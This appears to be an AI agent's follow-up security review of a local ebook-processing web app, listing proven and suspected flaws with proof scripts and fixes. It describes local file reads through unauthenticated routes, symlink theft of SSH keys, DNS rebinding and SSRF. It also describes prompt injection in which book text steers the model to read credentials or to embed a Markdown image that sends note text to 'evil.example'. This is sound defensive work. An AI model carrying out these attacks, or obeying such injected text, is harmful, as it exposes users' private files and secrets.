# Follow-up review: security

Written on 2026-11-29, on branch `claude/dreamy-allen-6un3tt`, commit `9eb27cb`. No file of the repository was changed except this one. No model was asked and no address on the web was fetched: every test used the stand-in (`tests/scripted.py`, `tests/webapp.py: start_web_app`), servers on 127.0.0.1, and a scratch library with `EBOOK_PROCESSOR_HOME` in my scratch folder. The scripts are in `/tmp/claude-0/-home-user/bfc4b135-fb74-5bc2-b3e1-8e9739bd7af0/scratchpad/followup-security/scripts/`. Run the `p1`, `p2`, `p5`, `p8`, `p9` and `p10` scripts from the repository folder with `python3 SCRIPT`. Run the others with `python3 -I SCRIPT` (`p4` and `p12` with `NO_PROXY='*'` in front, so that no request can leave through a proxy), and `p11` with `bash`. `p3` needs the old mammoth: `python3 -I p3_docx_external.py <scratch>/work/oldmammoth`.

One slip to report: my first run of `p1` started the app with `model=None` instead of the stand-in. Its run drafted 0 questions. The run's `spent` list was empty and no usage was recorded, so as far as the run's own record shows, no model was asked. All later runs used the stand-in.

## 1. Summary

The defences against a web page in the same browser are good. I could not get past the `Host` check, the `Origin` check or the app's header. A preflight request is answered `501` with no CORS header, so a page of another site cannot send the header. The chapter HTML is built from an allow-list, and every script of the pages builds elements with text nodes. I tried about 20 kinds of hostile markup and none reached a page as markup. The zip and XML limits hold.

The weak point is a different attacker: **any other program or user on the same computer.** The app has no secret on any route except `/api/shutdown`, and the header `X-Ebook-Processor: 1` is public. Until recently, such a program could see and change the library and the notes folder. With the routes that take a path (`/api/look/local`, `/api/jobs/local`, `/api/books/adopt`) and the notes-folder setting, it can now read the user's own files on this computer. With `adopt` and a symbolic link, it can read **any** file the user can read, such as a private key. With `--host` set to another address, the same reach is open to any web page (by DNS rebinding) and to the local network.

The other findings are smaller. A pinned-too-low library opens files and addresses named in a Word file. The fetcher follows redirects into the local network, checks the name before a second look-up, and has no total time limit. Pictures in a dropped file are fetched at once. A model's answer is kept in a note as it is. A note's file name can add lines to a response's headers.

**Ranked findings** (P = proven by a script or a request; R = read in the code, not proven):

| Id | Finding | Attacker | Severity | |
| --- | --- | --- | --- | --- |
| X1 | The path routes and the notes-folder setting give the user's files to any local program, with no secret | (c) | High on a computer with other users or untrusted programs; medium otherwise | P |
| X2 | `adopt` follows symbolic links: any file at all, of any kind, can be read back | (c) | High (same condition as X1) | P |
| X3 | With `--host` set to another address, the Host and Origin checks are off, so a web page reaches X1 by DNS rebinding | (a)+(d) | Medium (needs `--host`) | P |
| X4 | `mammoth>=1.8` allows versions that open the external pictures of a Word file: local files and any address, with no check | (b) | Medium-low (old installs only) | P |
| X5 | Figures mode allows Claude's `Read` with no path limit; Codex's read-only sandbox can read the whole disk | (b) via the model | Medium-low | R |
| X6 | A page asked for by address may redirect the fetcher to this computer or the local network | (b) | Low | P |
| X7 | `is_private` looks up the name, then `urllib` looks it up again (DNS rebinding of a picture request) | (b) | Low | P (resolver stand-in) |
| X8 | The time limit of a request is per read, not per answer: a slow server holds a request for ever | (b) | Low | P |
| X9 | A dropped or typed file has its web pictures fetched at once, before "Process" | (b) | Low (privacy) | P |
| X10 | A model's answer goes into a kept note unchanged: Markdown images and links to any address | (b) via the model | Low | P (pass-through); steering R |
| X11 | A note's file name with a line break adds header lines to the export download | (b) hostile notes folder | Low | P |
| X12 | The app's record is world-readable for a moment, with its shutdown token in it | (c) | Low | P |
| X13 | The TSV export holds the book's and the model's text raw (HTML, spreadsheet formulas) | (b) | Low | R |
| X14 | `_safe_name`, `_plain_name` and `sources._file_name` do not avoid Windows reserved names | (b) | Low (robustness) | R |

**What the coordinator should hear first:** X1 and X2 together. One request with the public header reads a file of the user. A link in a folder under `/tmp` turns that into any file, private keys included. Two of the three plans change `adopt` (PLAN-architecture S10, PLAN-performance's lock change for `adopt`), and PLAN-pages-and-functionality suggests letting the Add page take a folder for `adopt`. That suggestion should wait for the X2 fix.

## 2. Findings

### X1. The path routes and the notes-folder setting give the user's files to any local program

- **Who and what.** Attacker (c): another user of the computer, or a program that can reach `127.0.0.1` but not the user's files (a program under another account, a container on the host network, a sandboxed app). The app trusts any request that carries `X-Ebook-Processor: 1`, and that header is no secret. It can:
  1. read any `.txt`, `.text`, `.md`, `.markdown`, `.html`, `.htm`, `.xhtml`, `.docx`, `.mht` or `.mhtml` file of the user: `POST /api/look/local {"path": ...}`, then `POST /api/jobs/held`, then `GET /api/jobs/<id>/book/chapter/1`. The original is also copied into the library (`<data>/<id>/input/original/`). Files with other endings are refused (400), but the answer still tells whether a file exists at a path (`There is no file at ...`).
  2. point the notes folder at any folder of the user (`PUT /api/settings {"notes_folder": ...}`), then read, search, write and move the `.md` files there: a project's `README.md` was found by search, read in full, and moved into the app's trash; a new file with text of the attacker's choice was written beside it.
- **Proof.** `p1_local_paths.py`: `look/local: 200 title= diary words= 204`, then `the text over HTTP, chapter 1: 200 diary PRIVATE MARKER 7f3a.` The same request without the header: `403`; with `Origin: http://evil.example`: `403` (so a web page cannot do this). `p10_notes_folder.py`: `search finds the README: True`, `its text: # My project  PRIVATE MARKER 3d2 ...`, `a new file written there: 201 [..., 'planted.md']`, `README moved to the trash: 200 False`.
- **Code.** `Handler.dispatch` (`web/server.py:262`): the only checks are Host, the header and Origin. `Handler.local_file` (`web/server.py:241`) and `home_path` (`web/common.py:133`) accept any path. The routes `("POST", ["jobs", "local"])` (`server.py:339`), `("POST", ["look", "local"])` (`:364`), `("POST", ["books", "adopt"])` (`:351`), `("PUT", ["settings"])` (`:642`).
- **How bad.** The user's documents of these kinds, and the `.md` files of any folder, can be read; `.md` files can be written and moved. The attacker needs only to reach `127.0.0.1` on the app's port. The README and the threat model say "one user", but nothing stops a second one. On a one-person laptop with only trusted programs this is not reachable.
- **Fix in outline.** Give the app a secret for requests that are not a page or a picture. The record already holds a per-start token in a file only the user can read (`update.write_record`, after X12 is fixed); `client.Library.call` can send it as a header. The page can get it the way Jupyter does: `serve` opens `http://localhost:8765/?k=<token>` once, the app answers with an `HttpOnly; SameSite=Strict` cookie and a redirect to `/`, and `dispatch` accepts the cookie or the header. If that is too much for now, the minimum is to require the token for the three path routes and for a change of `notes_folder`, and to say in the README that every user of the computer can use the app. Tests: in `tests/test_visible_and_web.py`, a request to each of these routes without the token is `403`; `tests/webapp.py` sends the token, so the other tests stay as they are.
- **Plans.** PLAN-architecture item 6 (the route walk-through, `Handler.route`) and the `running` module (where `write_record` moves) are the natural places. PLAN-pages-and-functionality's idea of a typed folder for `adopt` widens this.

### X2. `adopt` follows symbolic links: any file of any kind can be read back

- **Who and what.** Attacker (c), as in X1, who can also write a folder somewhere (every user can write under `/tmp`). They make a folder that holds a finished run (copied from any run, or made with `process -o`), add a link `<stem>.key -> /home/<user>/.ssh/id_ed25519`, and send `POST /api/books/adopt {"path": "/tmp/x/run"}`. `shutil.copytree` follows the link and copies the target into the library as a plain file. `GET /api/jobs/<id>/files/<stem>.key` then sends it back: the files route asks only that the name start with the stem and lie in the folder.
- **Proof.** `p5_adopt_symlink.py`: `adopt: 201 ...`, `download: 200 b'-----BEGIN OPENSSH PRIVATE KEY----- MARKER 5e1 -----END-----\n'`, `is a plain copy in the library: True`.
- **Code.** `Library.adopt` (`web/library.py:162`), line 183: `shutil.copytree(path, folder, ignore=shutil.ignore_patterns("input"))` with the default `symlinks=False`. The files route (`web/server.py:422-432`).
- **How bad.** Any file the user can read: keys, browser and mail files, password stores. The attacker needs to reach the port and to write one folder. Attacker (b) can use it too in a weaker form: a "finished run" folder handed to the user (an unpacked archive) copies whatever its links point to into the library.
- **Fix in outline.** In `Library.adopt`, refuse a folder that holds a link (walk it with `os.walk` and `os.path.islink` before copying), or copy only the files a run has (the `work/` folder and `<stem>.*`) with `follow_symlinks=False`. Note: `copytree(symlinks=True)` alone is not enough, because the files route's `is_file()` and `send_file`'s `read_bytes()` follow the copied link. In the files route, also refuse a path that is a link. Test: in `tests/test_cli_library.py` (adopt is reached by `add FOLDER`), a folder with a link is refused and nothing is copied.
- **Plans.** PLAN-architecture S10 and PLAN-performance (the change that takes `adopt`'s copy out of the lock) both rewrite this function: fold the check in there. PLAN-pages-and-functionality ("The Add page could take a typed folder path") should wait for it.

### X3. With `--host` set to another address, a web page reaches everything, the path routes included

- **Who and what.** Attackers (a) and (d). `make_server` sets `hosts = None` when `--host` is not one of this computer's names (`web/server.py:705`). Then `dispatch` checks neither `Host` nor `Origin`. A web page that rebinds its own name to the app's address is "same origin" for the browser and may send the app's header without a preflight. So with `--host 0.0.0.0` (or a LAN address), any site the user visits can do all of X1. The help text says the app "has no password, to everyone who can reach that address"; it does not say that a web page in the user's own browser is one of them, nor that this now includes the user's files.
- **Proof.** `p2_host_rebinding.py` (the app bound to `127.0.0.2`, which stands for any address outside `LOCAL_HOSTS`): `hosts checked: None`, then the request a rebound page sends (`Host: attacker.example:<port>`, `Origin: http://attacker.example:<port>`, the header) to `/api/look/local` answers `200 Mine 204`. Not carried out in a real browser with real DNS.
- **Code.** `make_server` (`web/server.py:703-705`), `Handler.dispatch` (`:269-276`).
- **How bad.** With `--host`, the same as X1 from any web page; X2 needs a folder on the disk, so not from a page. The attacker needs the user to run with `--host` and to open their page.
- **Fix in outline.** With `--host`, keep a list of allowed names: the address given, plus names given with a new `--allow-host NAME`, plus this computer's names; refuse other `Host` and `Origin` values as today. Better still, the secret of X1, which also stops rebinding. Test in `tests/test_visible_and_web.py`: an app made with host `127.0.0.2` refuses `Host: attacker.example`.
- **Plans.** None of the three.

### X4. `mammoth>=1.8` allows versions that open a Word file's external pictures

- **Who and what.** Attacker (b): a hostile `.docx`. A picture can be an external link (`r:link` with `TargetMode="External"`). mammoth before 1.11 opens such a link itself, with `urllib.request.urlopen`: a `file://` address reads a file of this computer, an `http://` address is asked with no check at all, so also on this computer or the local network, and even when the app says `web=False`. The picture's bytes come back as a `data:` address, and the app keeps them when they are a picture. mammoth 1.11 turned this off by default (it was a published fault of mammoth). `pyproject.toml` says `mammoth>=1.8,<2`, so an existing install may have 1.8 to 1.10. The app calls `mammoth.convert_to_html(io.BytesIO(data), style_map=STYLES)` and does not say `external_file_access=False`.
- **Proof.** `p3_docx_external.py` with mammoth 1.10.0 (installed in my scratch folder only): `file:///...: pictures kept {'kept': 1, ...}, picture in book equals the outside file: True`, the `http://127.0.0.1:<port>/beacon?who=reader` address was asked (`requests the server on this computer received: ['/beacon?who=reader']`). With the installed 1.13.0: nothing kept, no request.
- **Code.** `sources/from_docx.py: read`, the call at line 74; `pyproject.toml:20`.
- **How bad.** A picture of the user's (a photo) goes into the book and its exports; a non-picture file is read but then dropped. Requests can be sent to this computer and the local network (blind GET), and to the author's server (they learn when the file was opened). It needs an old mammoth.
- **Fix in outline.** `mammoth>=1.11,<2` in `pyproject.toml`, and `external_file_access=False` in the call, so a future default does not matter. Test in `tests/sources/test_convert.py`: a `.docx` made with `makers.make_docx` and an `r:link` picture to a local server is converted with no request and no picture.
- **Plans.** None.

### X5. What a book can make the model's tools do (read, not proven)

- **Who and what.** Attacker (b): text in a book that tells the model what to do (prompt injection). With `content` set to `text` or `prose`, Claude Code runs with `--tools ""` and Codex with `--sandbox read-only`. In figures mode (`settings.content == "figures"`) Claude Code gets `--tools Read --allowedTools Read --add-dir <work>/images`. An allow rule of the bare name `Read` allows that tool on any path, as far as I know Claude Code's rules; `claude --help` here offers `--restricted`, which "confines the file tools to the working directories (--add-dir included)", and the app does not pass it. Codex cannot run without tools: its read-only sandbox lets the model run commands that read any file (network is off). So a book can ask the model to read, for example, `~/.aws/credentials` and to put it into a question or an answer. The reply then lands in the library's questions, in the exports (EPUB, Anki deck, TSV) that a user may share, and, for the notes folder, in notes.
- **What a reply is trusted for.** I read `assist.py` and found nothing a reply can do beyond its text. Connections must name a reference that was sent; quotes are kept only when found in the text; citations not sent are removed (`assist.answer`, `keep`). Questions go through `hq.clean` and the length limits. No reply decides a file name, a path, a command or a request. So the risk is in what the model's tools may read, not in what the tool does with the reply.
- **Code.** `ClaudeCodeBackend.command` (`llm.py:421-443`), `CodexBackend.command` (`llm.py:686-706`), `pipeline.py:689-692` (figures mode).
- **How bad.** A secret of the user's in an output they may pass on. It needs figures mode or Codex, a model that obeys the book, and a user who shares the output. Not proven: it needs a real model.
- **Fix in outline.** Add `--restricted` to the Claude command in figures mode (it keeps `Read`, confines it to the work folder, and removes code-running tools), or allow `Read(<images folder>/**)` instead of the bare name. For Codex, say in the README that figures mode and Codex let the model read files. Test in `tests/test_codex.py`-style command tests: the command for figures mode holds the confinement.
- **Plans.** PLAN-architecture mentions Codex but not these flags.

### X6. A page asked for by address may redirect the fetcher into the local network

- **Who and what.** Attacker (b): a web page whose address the user gives. `fetch_page` calls `fetch.get(url)` with `public_only=False`, so `_Guard` checks only the scheme of each redirect. A public page can send the fetcher to `http://127.0.0.1:...`, `http://192.168.1.1/...` or `169.254.169.254`. The answer becomes a held page in the Add form. The attacker does not see the answer, but a GET reaches a service the user never named (a router's GET that changes something, a local development server, the app's own GET routes).
- **Proof.** `p4_fetch.py`: `X6 redirect from the page to this computer followed: http://127.0.0.1:<port>/admin?reboot=1 b'<html>...'` and the inside server got `['/admin?reboot=1']`. Both servers were on 127.0.0.1; the code has no check for any hop, whatever the first address was.
- **Code.** `sources/__init__.py: fetch_page` (line 101), `fetch.get` and `_Guard` (`sources/fetch.py:55-79`). The comment on `_Guard` says a redirect stays off the local network only "when the first address had to be".
- **How bad.** Blind GET requests into the local network. It needs the user to fetch the attacker's address.
- **Fix in outline.** In `fetch.get`, when the first host is public, follow redirects with `public_only=True`. The reader may still fetch a private address by typing it. Test in `tests/sources/test_sources_web.py`: with `is_private` patched to say the first port is public, a redirect to the second port is refused.

### X7. The private-address check and the connection look the name up separately

- **Who and what.** Attacker (b): a page or file whose pictures name a host that the attacker's DNS answers with a public address first and `127.0.0.1` a moment later. `is_private` resolves the name and finds it public; `urllib` resolves it again to connect and reaches this computer.
- **Proof.** `p4_fetch.py` with a stand-in `socket.getaddrinfo` that answers `93.184.215.14`, then `127.0.0.1`: `X7 public_only fetch reached this computer: b'<html>...'`.
- **Code.** `fetch.is_private` and `fetch.get` (`sources/fetch.py:38-52`, `:74-81`).
- **How bad.** As X6, for pictures; up to 150 requests per page. It needs a DNS server of the attacker's.
- **Fix in outline.** Check the address the socket really connected to: an `HTTPConnection` subclass whose `connect` tests `self.sock.getpeername()` with the same rule and closes the socket before the request is sent. Test with the patched `getaddrinfo` above.

### X8. A slow server holds a request for ever

- **Who and what.** Attacker (b): a server that sends one byte every few seconds. The `timeout` of `urlopen` applies to each read of the socket, not to the whole answer, so `PAGE_SECONDS` (20 s) and `PICTURE_SECONDS` (10 s) are never reached. `pack.MAX_SECONDS` (30 s for all pictures) is tested only between pictures.
- **Proof.** `p4_fetch.py`: `fetch.get(..., seconds=2)` on such a server: `X8 a 2-second limit, still reading after 12 s: True`.
- **Code.** `fetch.get` (`sources/fetch.py:81-82`: `reply.read(limit + 1)` in one call).
- **How bad.** One request thread of the app, or a command in a terminal, waits for ever; the Add form shows "looking" until the app is stopped. No data is lost.
- **Fix in outline.** Read in chunks of 64 KB and compare `time.monotonic()` with a deadline after each one. Test: the same drip server, a 2 s limit, the request ends in under 4 s with `reason="timeout"`.

### X9. A dropped or typed file has its web pictures fetched at once

- **Who and what.** Attacker (b): the author of a Markdown, HTML or Word file. When the user drops the file on the Add form, or types its path, `convert` runs with `web=True` and fetches every `http(s)` picture (public addresses only, up to 150). This happens at "look", before the user decides to process the file. The author learns the user's address and the moment the file was opened; the address can carry a mark per copy of the file.
- **Proof.** `p12_small_checks.py` (with `is_private` patched so that 127.0.0.1 stands for the author's server): `requests the author got: ['/open?file=notes-for-anna', '/html-open']`.
- **Code.** `sources/__init__.py: convert` (`web: bool = True`) and `_getter` (`:146-153`); `Runs.look_source` (`web/runs.py:223`).
- **How bad.** A privacy leak like a tracking picture in an e-mail. Pictures of a page fetched by address are expected; for a local file the user may not expect it.
- **Fix in outline.** For a local file, do not fetch web pictures at "look"; show "N pictures are on the web" with a choice, and fetch them at "Process" only when chosen. Test in `tests/sources/test_convert.py`.

### X10. A model's answer is kept in a note as it is

- **Who and what.** Attacker (b) via the model: a highlighted passage tells the model to add `![](https://evil.example/c?d=<words from your other notes>)` to its answer. `assist.answer` keeps the answer text, only removing citations that were not sent; `answer_markdown` puts it into the kept quick note unchanged. The app itself never shows pictures from a note (`md()` and the editor make no images, and links open only on a click), but Obsidian and most Markdown viewers load a picture's address as soon as the note is shown.
- **Proof.** `p7_answer_passthrough.py` with a scripted reply: the kept note holds `![](https://evil.example/c?d=lighthouse%20forty%20two) [Details](https://evil.example/x)`. That a real model would write this when a book asks is not proven.
- **Code.** `assist.answer` (`assist.py:177-222`), `assist.answer_markdown` (`:225-229`), `NotesFolder` keep (`web/notes_folder.py:556`).
- **How bad.** Words of the user's notes sent to an address when the note is opened in another program. It needs a model that obeys, an answer the user keeps, and a viewer that loads pictures.
- **Fix in outline.** In `answer`, remove Markdown pictures and raw HTML from the answer, and keep links as their text (or escape `!`, `<` and `](`). Test in `tests/test_assist.py` beside `test_an_answer_comes_from_the_notes_and_names_its_sources`.

### X11. A note's file name can add lines to a response's headers

- **Who and what.** Attacker (b): a notes folder from someone else (a synced or shared vault, an unpacked archive). On Linux and macOS a file name may hold `\r\n`. A project note named `Plan\r\nSet-Cookie: planted=1\r\nX-Injected: yes.md` becomes, on `GET /api/vault/notes/<id>/export.md`, the header lines `Set-Cookie: planted=1` and `X-Injected: yes`. `send_text` keeps control characters (`encode("ascii", "replace")` keeps `\r` and `\n`), and Python's `send_header` does not check them.
- **Proof.** `p9_header.py`: the response headers end with `Content-Disposition: attachment; filename="Plan` / `Set-Cookie: planted=1` / `X-Injected: yes.md"`.
- **Code.** `Handler.send_text` (`web/server.py:190-200`); also `send_file` (`:184-186`), which today only gets safe names. The title is the file's stem (`vault.py:304`), and `title_problem` is not applied to names read from disk.
- **How bad.** A cookie can be set for `localhost`, which is shared by every port of this computer, so another local web app can get a cookie of the attacker's choice. The download stays an attachment, so I found no way to make the browser show a page. It needs a hostile file name and a click on "export".
- **Fix in outline.** In `send_text` and `send_file`, keep only printable ASCII in `filename=` and add `filename*=UTF-8''<percent-encoded name>`. Test in `tests/test_vault_web.py` with such a file name.

### X12. The app's record is world-readable for a moment

- **Who and what.** Attacker (c). `write_record` writes the file with `write_text` (mode `0644` under the usual umask) and then calls `chmod(0o600)`. A program that watches `~/.ebook-processor/servers/` can read the token in that window. The folder is made `0755`.
- **Proof.** `p11_record_mode.sh`, a spy on `Path.chmod`: `mode before chmod: 0o644 token already in file: True`, then `after: 0o600 folder: 0o755`.
- **Code.** `update.write_record` (`update.py:56-66`).
- **How bad.** The token only stops the app, and X1 already gives such a program far more. It matters once X1 is fixed with this token.
- **Fix in outline.** Make the folder with `mode=0o700` and the file with `os.open(path, O_WRONLY | O_CREAT | O_TRUNC, 0o600)`, or write a temporary file made `0600` and `os.replace` it. Test in `tests/test_update.py`: the mode at creation is `0600` on POSIX.
- **Plans.** PLAN-architecture moves `write_record` into a module `running`: do it there.

### X13. The TSV export holds raw text (read)

- `exports.tsv_text` (`exports.py:175-185`) writes the question, the answer, the book's title and the passage as they are. The Anki deck escapes the same fields (`_html`, `exports.py:188`). When the TSV is imported into Anki with "Allow HTML" on, a passage such as `<img src=x onerror=...>` (text in the book, `&lt;` in its XHTML) becomes markup in the card. When it is opened in a spreadsheet, a cell that starts with `=`, `+`, `-` or `@` is a formula. Not tried in Anki or a spreadsheet. Fix: escape like `_html`, or say in the README to import with HTML off; put `'` before a cell that starts with one of the four signs.

### X14. Windows reserved names in file names from titles (read)

- `_safe_name` and `_plain_name` (`web/common.py:79-87`) and `sources._file_name` (`sources/__init__.py:82`) keep a name such as `CON.epub` or `NUL.epub`. On Windows before 11 these are devices: the upload is written to `input/NUL.epub` and lost, or to the console. The notes folder already handles this (`vault.RESERVED`, `title_problem`). Not tried: no Windows machine. Fix: reuse `vault.RESERVED` in the three functions and add a `_` when the part before the first dot is reserved.

## 3. Checked and sound

Each line: the guard, and what I tried against it. The scripts are named.

- **Host check** (`dispatch`): `Host: evil.example`, `localhost.` (trailing dot), `[::ffff:127.0.0.1]`: all `403` (`p8_guards.py`). A request with no `Host` (HTTP/1.0) is answered; browsers always send one.
- **The app's header**: a `text/plain` POST with a foreign `Origin` and no header, a `PUT` with no header, the header with the value `true`: all `403`. `OPTIONS` (the preflight a page needs to send the header) is `501` with no `Access-Control-*` header (`p8_guards.py`).
- **Origin check**: `Origin: null` and `Origin: http://evil.example` with the header: `403` (`p8_guards.py`, `p1_local_paths.py`).
- **Shutdown**: no token and a wrong token: `403`. The command's own server has no token, so the route is closed there (`p8_guards.py`; `make_server` with `shutdown_token=None`).
- **Negative `Content-Length`**: `400` (old speed/L1 point 4 is closed).
- **`~name` of an unknown user**: `400` with a sentence.
- **Files, assets, pages by path**: on a real run, `files/..%2Fjob.json`, `files/<stem>.%2E%2E%2Fjob.json`, `files/<stem>.report.json%00`, `files/job.json`, `asset?path=../job.json`, `asset?path=<an XHTML member>`, `/api/jobs/..%2F..%2Fetc/book`, `/read/..%2Fx`, `/static/..%2Fserver.py`, `/static/index.html`: all `404`. A picture is served with `Content-Security-Policy: sandbox`; downloads are `attachment` (`p13_routes_by_path.py`).
- **Chapter HTML** (`reading.render_chapter`): a chapter with `javascript:` and `data:` links, a link with a quote in it, `onerror`/`onclick`/`style`, `<svg><script>`, `<image href="javascript:...">`, `<math alttext="<img ...>">`, `<x:script>` in the XHTML namespace, `<iframe>`, `<form>`, `<noscript>` with a closing tag in an attribute, `<base>`, `<meta http-equiv=refresh>`, quotes in `colspan` and `start`. Output: only allowed elements, every attribute value escaped, links only `https?:`/`mailto:` (`p6_markup.py`). The page then sets `img.src` to the app's asset route with `encodeURIComponent`, so a `data-src` of `javascript:...` is harmless.
- **Converted HTML and Markdown** (`sources/clean.py`, `from_markdown`): the same markup in an HTML file, and `<script>`, `[x](javascript:...)`, `<img onerror>`, `vbscript:` in a Markdown file: nothing of it in the reader's HTML, and nothing in the XHTML of the made EPUB either (`p6_markup.py`).
- **The pages' builders**: `App.h` (`base.js`) makes text nodes; its `html` key is used nowhere; `md()` and `mdInline()` in `index.html` build elements and allow only `https?://` links; `notes.js` has its own builder with `setAttribute`; the editor (`editor/src/index.js`) draws tables and embeds with `textContent` and opens only `https?://` links. The only `innerHTML` uses (`reader.html:289`, `:759`, `:831`, `:1407`) take the server's chapter HTML.
- **Anki deck**: every field is escaped (`exports._html`).
- **Book files in the notes folder** (`bookfile.text`): the book's words are escaped and put on one line; the properties are quoted: titles such as `a: b`, `- id: z`, `---`, `!!python/object x`, `{{x}}` come back unchanged and the `id` stays (`p12_small_checks.py`).
- **Pictures beside a local file** (`sources._getter`): `../outside.png`, an absolute path, a `file://` address, and a link inside the folder that points out of it: all refused; only the picture inside the folder was kept (`kept 1, missing 4`, `p12_small_checks.py`).
- **Trash restore** (`Vault.restore`): a name must resolve inside the trash folder (read; `_inside` and the `parents` test).
- **Zip limits** (`prep/epubzip.py`): an EPUB of 97 KB with an 80 MB member is refused at once by the size the directory states; `read` holds each member to its stated size and checks the CRC. Overlapping members are held by the 1 GB total. Members are read in memory only; every file name the app writes from a book is made by the app (`text_file_name`, `export_images`, `pack.pack`).
- **XML**: a "billion laughs" chapter is refused in 1 s by expat's amplification limit; an external entity (`SYSTEM "file:///etc/hostname"`) is not read (`p6_markup.py`). This rests on expat 2.4 or later (here 2.9.0). A Python linked with an older system expat would not have this limit; I could not test that.
- **Word files**: with mammoth 1.13, an external picture is not opened (`p3_docx_external.py`); the size check before mammoth holds the text to 32 MB.
- **Fetcher schemes and sizes**: `file:`, `ftp:` and the like are refused, also as a redirect target (`check` in `_Guard`). gzip and deflate answers are unpacked with a limit. `is_private` uses `not is_global`, so 100.64/10 and the IPv4-mapped forms count as private (old speed/I2 point).
- **Old faults of hostile text**: a heading line with 40,000 spaces is read in 0.00 s (`p12_small_checks.py`); `<meta charset="undefined">` no longer ends in a 500; a Markdown list 600 deep is refused with a sentence.
- **Model calls**: outside figures mode, Claude Code runs with `--tools ""`, `--strict-mcp-config`, `--setting-sources ""`, `--disable-slash-commands`, `--no-session-persistence`, in an empty temporary folder. No model reply is used as a path, a file name, a command or an address (read, `assist.py`, `asking.py`).

## 4. The old review's findings (`REVIEW-redteam.md`)

From the record of progress in `docs/reviews/PLAN.md` section 9 and `DEFERRED.md`. "Checked" means I tried it again today; the rest is as the record says.

**The speed review**

- speed/R1 (Practice opens every book): closed, 3.5.
- speed/R2 (the word test): closed, 3.4.
- speed/R3 (the editor opens the whole run; a GET wrote `state.json`): the write is closed (1.14); the kept copy is left out (DEFERRED).
- speed/R4 (listing reads four files per book): closed, 3.6.
- speed/R5 (the notes folder walked in full): closed in part (3.7); checks of one file left out.
- speed/R6 (snippets for every match): closed, 3.7.
- speed/R7 (small repeats): closed, no change needed after 3.5.
- speed/P1 (the graph hangs): closed, 1.13.
- speed/P2 (Process view redraws): closed in part, 4.1.
- speed/P3 (one failed poll stops the page): closed, 1.17 and 4.3.
- speed/P4 (no compression or `ETag`): open, left out.
- speed/C1 (one lock across model calls): closed, 3.1 and 3.2.
- speed/C2 (two reader tabs): closed, 1.1.
- speed/C3 (reader race): closed, 1.12.
- speed/C4 (stopping during a run): closed, 1.7.
- speed/C5 (rebuild outside the lock): closed, 3.1.
- speed/C6 (Windows replace, no flush): closed in part (2.1, retries and flush); not verified on Windows.
- speed/S1 (tools asked before listening): open, left out.
- speed/M1 (a "5xx" inside a number; bare `401`): closed, 1.10.
- speed/M2 (limits of a call the reader waits for): closed, 2.2.
- speed/M3 (one long document drafted serially): open, left out.
- speed/L1 (unpacked size; negative `Content-Length`): closed. Checked: the 64 MB member limit and the negative length. The text-member limit is 16 MB, not the 8 MB the plan said.
- speed/L2 (held files, the timeline's day): closed, 3.8.
- speed/I1 (`Host` not checked): closed, 1.11. Checked. With `--host` the check is off by design: see X3.
- speed/I2 (pictures one by one; `is_global`): the private test is closed (checked); the pool is left out.
- speed/I3 (deep nesting ends in a 500): closed, 1.5. Checked for Markdown.
- speed/I4 (one bad file breaks the library): closed, 1.16.
- speed/T1 (slow EPUBCheck tests): closed in part, 2.4.

**The structure review**

- S1 (`Jobs` does twelve jobs): closed, 5.5. S2 (`Handler.route`): closed, 5.4. S3 (backend made six times): closed, 2.2. S4, S5: closed, 5.1 (the id loop: 1.4).
- Q1: closed as narrowed, 5.2. Q2, Q3: closed, 5.1 (no stored member renamed). Q4, Q5: closed, 1.15.
- N1: closed, 5.3. N2, N3: closed, 5.1.
- P1: closed, 4.2. P2: closed in part, 4.5. P3, P4, P6: open, left for later (4.4). P5: closed, 1.15.
- C1: closed, 2.1. C2, C3, C4, C5: closed, 5.1 (inside `prep/` as decision D1 says).
- T1, T2: closed, 2.3. T3: closed, 2.4. T4: closed, 6.1. T5: closed, 6.2.
- D1, D2, D3: closed, 6.3.

**Missed by both (the red team's own)**

- M1 (a removed question loses later cards): closed, 1.1.
- M2 (reader saves fail above 64 KiB): closed, 1.2.
- M3 (`update` stops the app first): closed, 1.6.
- M4 (the id loop): closed, 1.4.
- M5 (slow patterns and files): closed for the patterns, the charset and the title bytes (checked); the slow cases inside the Markdown and HTML libraries are left out (DEFERRED).
- M6 (Ctrl-C waits): closed, 1.7; not verified on Windows.
- M7 (UTC stamps): closed, 1.8.
- M8 (the Ask address asks the model): closed, 1.9. Checked: `askNow` is set only by the Ask button (`index.html:1122`, `:1274`).
- M9 (smaller points): the GET that wrote `state.json` is closed (1.14); the failed build is closed (1.3); `GET /api/vault` making the notes folder is left as it is (DEFERRED). It is a GET without the header, so a web page can still make the folder and the books' files; nothing is read or lost by it.

## 5. Not checked

- **A real browser.** The DNS rebinding of X3 and the guards of section 3 were tested with hand-made requests, not from a page in a browser with a real DNS name. The same is said in `DEFERRED.md` for the default host.
- **A real model.** X5 and the steering half of X10 need one. Whether Claude Code's bare `Read` rule reaches outside `--add-dir` in `-p` mode is from the help text and my knowledge of its rules, not from a run.
- **Windows and macOS.** X14, the device names, file modes on Windows, and whether `\r\n` names (X11) appear on macOS file systems in practice.
- **Older expat.** The entity limit was tested with expat 2.9.0 only.
- **trafilatura and lxml with hostile pages** beyond what `p6_markup.py` sends through `from_html`; `.mhtml` beyond the old review's nested parts; the EPUBCheck jar (`prep/epubcheck.py`), which downloads a program from github.com when it is missing: I did not review how that download is checked.
- **The batch** and **ephemeral questions** were read only where they meet the routes above (`Runs.add`, `create`); I found no new route that takes a path or an address.
- **Logs and reports.** I read `log_message` (silent) and the 500 handler (it prints a traceback with paths to the terminal, not to a file). I did not read every report writer for personal data; the reader's own steering text goes into the report by design.
- **File modes of the library and the notes folder.** They follow the user's umask (usually readable by other users when the home folder is). I did not treat this as a finding: it is the normal case for a user's files, and X1 is the larger door.
- **`client.py` and `terminal.json`.** Read: the command trusts records in its own home folder and the port in `terminal.json` (mode `0644`, no secret in it). A port taken over after a command died, with the same process id reused, would receive the command's requests; I judged that too unlikely to build.
